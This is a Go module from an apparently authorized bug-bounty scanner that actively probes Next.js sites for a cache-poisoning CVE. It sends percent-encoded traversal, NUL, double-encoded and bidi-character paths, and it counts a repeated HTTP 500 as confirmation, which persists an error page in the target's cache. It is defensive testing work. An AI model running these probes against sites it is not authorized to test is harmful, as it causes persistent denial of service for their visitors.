// Package nextcachepoison tests for CVE-2026-94484 (GHSA-mcj8-r9mp-w47p):
// "Cache poisoning in Next.js SSG/ISR rendering leads to cross-user
// content substitution and persistent denial of service". Next.js
// apps that have a root-level catch-all page ("app/[...slug]/page.tsx"
// or "pages/[...slug].js") alongside statically generated (SSG) or
// Incremental Static Regeneration (ISR) routes computed their shared
// response-cache key from the request pathname alone -- not scoped to
// WHICH registered route actually produced the response. Fixed in
// Next.js 15.5.27 / 16.3.8 by namespacing every cache entry under its
// source route (see upstream PR "Scope response cache keys to their
// source route").
//
// This is a DIFFERENT bug class from internal/modules/cachepoison
// (a CDN/reverse-proxy keying its cache by URL but not by some
// unkeyed request header the origin still varies on) -- here the
// insufficient scoping is inside Next.js's OWN incremental-cache
// layer, no intermediary cache or special header required at all.
// Don't confuse the two or duplicate their logic.
//
// ## What this package actually proves, and why
//
// The advisory describes two impacts: (1) "cross-user content
// substitution" -- one route's cached response overwrites another
// route's, so a real page starts serving a different route's content
// to every visitor, and (2) "persistent denial of service" -- certain
// valid percent-encoded URLs on an App Router catch-all return HTTP
// 500 instead of the page, and that error response is itself what
// gets cached/persisted.
//
// Before writing any detection logic, this was reproduced live
// against a real, minimal Next.js 15.5.26 app (App Router, a root
// "[...slug]" catch-all plus a static "/about" page, both with ISR),
// built and run locally, and compared request-for-request against the
// identical app rebuilt on the patched 15.5.27. That lab work found:
//
//   - A behavioral precondition IS safely, honestly observable from
//     the outside: requesting any never-seen-before path at the
//     domain root gets served (200, not 404) with Next's own
//     "x-nextjs-cache" header flipping MISS -> HIT on a second
//     identical request -- proof a root catch-all is serving
//     arbitrary unknown paths through the SSG/ISR response cache.
//     BUT this precondition alone is NOT the vulnerability: the exact
//     same MISS->HIT behavior was reproduced against the PATCHED
//     15.5.27 build too (it's just normal dynamicParams/ISR caching).
//     Treating it as a finding by itself would be a textbook false
//     positive, so this package only ever uses it as a cheap gate
//     before the real, differential probe below -- never as evidence.
//   - Attempting to reproduce impact (1), the cross-route cache-key
//     collision, requires forcing two DIFFERENTLY REGISTERED routes
//     (e.g. the static "/about" page and the catch-all) to compute
//     the identical cache key for the identical final pathname. On
//     Vercel's own platform this is plausible via the internal
//     x-matched-path/x-invoke-path routing headers their edge layer
//     uses to tell the Next.js process which route already matched
//     upstream -- but those headers were directly tested against a
//     self-hosted `next start` (minimalMode disabled, which is the
//     overwhelming majority of real-world self-hosted deployments)
//     and had ZERO effect: ordinary filesystem/route-priority
//     matching still won. No safe, generic, externally-reachable way
//     to force that specific collision was found. Rather than guess
//     at a payload that cannot be verified, this package does NOT
//     attempt impact (1) at all -- the same "never attempt an
//     exploitation step you can't construct safely and generically"
//     principle internal/modules/nextjsog and internal/modules/ssrf
//     already follow for their own unreachable escalation steps.
//   - Impact (2), the percent-encoded-path HTTP 500, IS something
//     this package actively, differentially probes for (see Test).
//     Reproducing the EXACT trigger payload wasn't achieved in this
//     app's minimal lab config either (App Router route resolution
//     swallowed every malformed/traversal/zero-width percent-encoding
//     variant tried and either served the page or a clean 400) --
//     real targets vary (custom servers, standalone output,
//     middleware, specific route-segment configs the advisory doesn't
//     fully enumerate), so rather than hardcode one guessed-at payload
//     as "the" signature, this package tries a SET of independent,
//     real percent-encoding techniques known to confuse path
//     normalization (encoded traversal, encoded literal slash inside
//     a segment, double-encoding, encoded NUL, encoded zero-width/
//     bidi-control characters) against a fresh, never-requested nonce
//     path each time, and only ever trusts a HIT if it reproduces
//     TWICE in a row on the identical URL (ruling out one transient
//     crash) while a plain control request to a sibling nonce path
//     stays healthy at 200 (ruling out "the whole origin is down").
//
// Findings are only ever created from that fully-differential,
// twice-confirmed 500 reproduction. Severity is Medium (matching the
// advisory's own CVSS 6.3), not Critical -- what's proven here is a
// persistent-cache/availability impact, not the cross-user content
// substitution impact, and the description says so explicitly.
package nextcachepoison

import (
	"context"
	"crypto/rand"
	"crypto/tls"
	"encoding/hex"
	"fmt"
	"io"
	"net/http"
	"net/url"
	"strings"
	"time"

	"bbtool/internal/httpcheck"
	"bbtool/internal/httpproxy"
	"bbtool/internal/rawreq"
)

const SeverityMedium = "medium"

// Finding is one observation from this package.
type Finding struct {
	Title       string
	Severity    string
	Description string
	Evidence    string
	URL         string
	Exploited   bool
	RawRequest  string
}

func newClient(ctx context.Context) *http.Client {
	transport := &http.Transport{TLSClientConfig: &tls.Config{InsecureSkipVerify: true}}
	httpproxy.Apply(ctx, transport)
	return &http.Client{
		Timeout:   15 * time.Second,
		Transport: transport,
		CheckRedirect: func(req *http.Request, via []*http.Request) error {
			return http.ErrUseLastResponse
		},
	}
}

func randomSegment() string {
	b := make([]byte, 8)
	_, _ = rand.Read(b)
	return "bbtool-ncp-" + hex.EncodeToString(b)
}

type response struct {
	status    int
	nextCache string // the "x-nextjs-cache" response header, if any
	poweredBy string
	body      string
	rawReq    string
}

func fetch(ctx context.Context, client *http.Client, targetURL string) (response, error) {
	req, err := http.NewRequestWithContext(ctx, http.MethodGet, targetURL, nil)
	if err != nil {
		return response{}, err
	}
	req.Header.Set("User-Agent", "bbtool/0.1 (authorized-scan)")
	rawReq := rawreq.Capture(req)
	resp, err := client.Do(req)
	if err != nil {
		return response{}, err
	}
	defer resp.Body.Close()
	body, err := io.ReadAll(io.LimitReader(resp.Body, 256*1024))
	if err != nil {
		return response{}, err
	}
	return response{
		status:    resp.StatusCode,
		nextCache: resp.Header.Get("X-Nextjs-Cache"),
		poweredBy: resp.Header.Get("X-Powered-By"),
		body:      string(body),
		rawReq:    rawReq,
	}, nil
}

// looksLikeNextJS reports whether res carries any of the handful of
// response signals ONLY a real Next.js server (not a generic 404/block
// page) ever sends: its own "X-Powered-By: Next.js" header, its own
// "x-nextjs-cache"/"x-nextjs-prerender" incremental-cache headers, or
// its "__NEXT_DATA__"/"self.__next_f" hydration payload in the body.
func looksLikeNextJS(res response) bool {
	if strings.EqualFold(res.poweredBy, "Next.js") {
		return true
	}
	if res.nextCache != "" {
		return true
	}
	return strings.Contains(res.body, "__NEXT_DATA__") || strings.Contains(res.body, "self.__next_f")
}

// cacheHeaderPresent reports whether res shows Next's own incremental
// response-cache was consulted at all (MISS, HIT, or STALE) -- this is
// the ISR/SSG-serving signal, independent of whether this is the
// vulnerable or patched behavior.
func cacheHeaderPresent(res response) bool {
	c := strings.ToUpper(res.nextCache)
	return c == "MISS" || c == "HIT" || c == "STALE"
}

// encodingVariants are independent, real percent-encoding techniques
// known to confuse path/segment normalization in web frameworks --
// NOT a single guessed-at payload. applied(nonce) returns the full
// path to request for a given fresh random nonce segment; each is
// tried against its OWN fresh nonce so an earlier technique creating a
// cache entry can never influence a later technique's result.
var encodingVariants = []struct {
	name    string
	applied func(nonce string) string
}{
	{"encoded traversal prefix", func(n string) string { return "/..%2f..%2f" + n }},
	{"encoded literal slash inside the segment", func(n string) string { return "/" + n + "%2Ftail" }},
	{"double percent-encoding", func(n string) string { return "/%2561%2562" + n }},
	{"encoded NUL byte", func(n string) string { return "/" + n + "%00" }},
	{"encoded zero-width/bidi-control characters", func(n string) string { return "/" + n + "%E2%80%8B%E2%80%AE" }},
	{"incomplete multi-byte percent-encoding", func(n string) string { return "/" + n + "%E2%82" }},
}

// Check actively tests baseURL (a scheme+host, e.g. "https://example.com")
// for CVE-2026-94484. It never touches any page the crawl actually
// discovered -- every path it requests is a freshly generated random
// nonce the real application never defines, so a legitimate route can
// never be mistaken for, or disturbed by, this check.
func Check(ctx context.Context, baseURL string, onAttempt func(string)) []Finding {
	client := newClient(ctx)
	base := strings.TrimRight(baseURL, "/")

	// Step 1: cheap applicability gate. A fresh nonce at the domain
	// root must come back 200 (a real root-level catch-all swallowing
	// unknown paths), not a 404/block page, and Next's own
	// incremental-cache header must show up at all. This gate alone
	// proves nothing about the vulnerability (identical behavior was
	// reproduced against the PATCHED 15.5.27 build during this
	// package's own development) -- it only decides whether the much
	// more expensive, fully-differential probe in step 2 is worth
	// running at all.
	gateNonce := randomSegment()
	if onAttempt != nil {
		onAttempt("nextcachepoison: checking for a root-level catch-all serving unknown paths via /" + gateNonce)
	}
	first, err := fetch(ctx, client, base+"/"+gateNonce)
	if err != nil || first.status != http.StatusOK || httpcheck.LooksLikeBlockPage(first.body) {
		return nil
	}
	if !looksLikeNextJS(first) {
		return nil
	}
	second, err := fetch(ctx, client, base+"/"+gateNonce)
	if err != nil || second.status != http.StatusOK {
		return nil
	}
	if !cacheHeaderPresent(first) && !cacheHeaderPresent(second) {
		// No ISR/SSG response-cache signal at all -- this deployment
		// either isn't using Next's incremental cache for unknown
		// paths, or isn't Next.js. Nothing to test further.
		return nil
	}

	var out []Finding
	for _, variant := range encodingVariants {
		if ctx.Err() != nil {
			break
		}
		if f := tryVariant(ctx, client, base, variant.name, variant.applied, onAttempt); f != nil {
			out = append(out, *f)
			// One fully-confirmed, twice-reproduced 500 already proves
			// the persistent-DoS impact; trying every remaining
			// variant on top of that adds risk (more error pages
			// persisted into this real app's cache) without adding
			// confidence.
			break
		}
	}
	return out
}

func tryVariant(ctx context.Context, client *http.Client, base, name string, applied func(string) string, onAttempt func(string)) *Finding {
	controlNonce := randomSegment()
	payloadNonce := randomSegment()
	payloadPath := applied(payloadNonce)

	if onAttempt != nil {
		onAttempt(fmt.Sprintf("nextcachepoison: trying %s at %s%s", name, base, payloadPath))
	}

	control1, err := fetch(ctx, client, base+"/"+controlNonce)
	if err != nil || control1.status != http.StatusOK {
		return nil // can't tell a real effect from pre-existing instability
	}

	payloadURL := base + payloadPath
	attempt1, err := fetch(ctx, client, payloadURL)
	if err != nil || attempt1.status != http.StatusInternalServerError {
		return nil // this technique had no effect against this target
	}

	// Re-check a SIBLING control path immediately: if the whole origin
	// is simply down/degraded right now, every request (encoded or
	// not) would 500, and that's not this vulnerability.
	control2, err := fetch(ctx, client, base+"/"+randomSegment())
	if err != nil || control2.status != http.StatusOK {
		return nil
	}

	// THE DECISIVE STEP: re-request the EXACT SAME payload URL again.
	// A one-off crash recovers; a persisted/cached error response does
	// not -- that's the "persistent denial of service" the advisory
	// describes, and the only thing this package ever trusts enough to
	// report.
	if onAttempt != nil {
		onAttempt("nextcachepoison: re-requesting the same URL to check the 500 persisted (cache poisoning) rather than being a one-off error")
	}
	attempt2, err := fetch(ctx, client, payloadURL)
	if err != nil || attempt2.status != http.StatusInternalServerError {
		return nil
	}

	persistedNote := ""
	if attempt2.nextCache != "" {
		persistedNote = fmt.Sprintf(" (second response's own x-nextjs-cache header: %q)", attempt2.nextCache)
	}

	return &Finding{
		Title:     "Next.js SSG/ISR Cache Poisoning -- Persistent 500 via Percent-Encoded Catch-All Path (CVE-2026-94484)",
		Severity:  SeverityMedium,
		Exploited: true,
		Description: fmt.Sprintf(
			"This Next.js application's root-level catch-all route serves unknown paths through its SSG/ISR response "+
				"cache (confirmed via the x-nextjs-cache header on an ordinary, never-seen-before path). Requesting a "+
				"single unauthenticated, valid-but-unusual percent-encoded URL (%s: %s) returned HTTP 500 instead of a "+
				"page, and requesting that EXACT SAME URL again ALSO returned HTTP 500%s -- while a sibling, plainly-"+
				"encoded path requested at the same two moments stayed healthy at HTTP 200, ruling out a general outage. "+
				"That persistence across two independent requests is the signature of CVE-2026-94484 / GHSA-mcj8-r9mp-"+
				"w47p: Next.js's response-cache key for a root-level catch-all page is insufficiently scoped, so this "+
				"single crafted request keeps serving an error page to every visitor of that exact URL until the entry "+
				"is revalidated or the deployment is restarted -- a persistent, unauthenticated denial of service. The "+
				"advisory also documents a related cross-user content-substitution impact (one route's cached response "+
				"overwriting a different route's); this finding demonstrates the availability impact specifically, not "+
				"that one. Upgrade Next.js to >=15.5.27 (or >=16.3.8), which scopes every response-cache entry to its "+
				"source route instead of the bare pathname.",
			name, payloadURL, persistedNote,
		),
		Evidence: fmt.Sprintf(
			"control (plain nonce) before: HTTP %d; payload (%s) attempt 1: HTTP %d; sibling control after: HTTP %d; payload attempt 2 (same URL): HTTP %d%s",
			control1.status, name, attempt1.status, control2.status, attempt2.status, persistedNote,
		),
		URL:        payloadURL,
		RawRequest: attempt2.rawReq,
	}
}

// hostBaseURL is a small helper scan.go can use to turn a probed host
// string into a scheme+host base URL when it doesn't already have one
// at hand; kept here so every caller builds it the same way.
func hostBaseURL(scheme, host string) string {
	u := &url.URL{Scheme: scheme, Host: host}
	return u.String()
}

// CheckHost is a convenience wrapper around Check for callers that
// only have a bare scheme and host (no path) -- e.g. the once-per-host
// asset loop in internal/scan/scan.go.
func CheckHost(ctx context.Context, scheme, host string, onAttempt func(string)) []Finding {
	return Check(ctx, hostBaseURL(scheme, host), onAttempt)
}
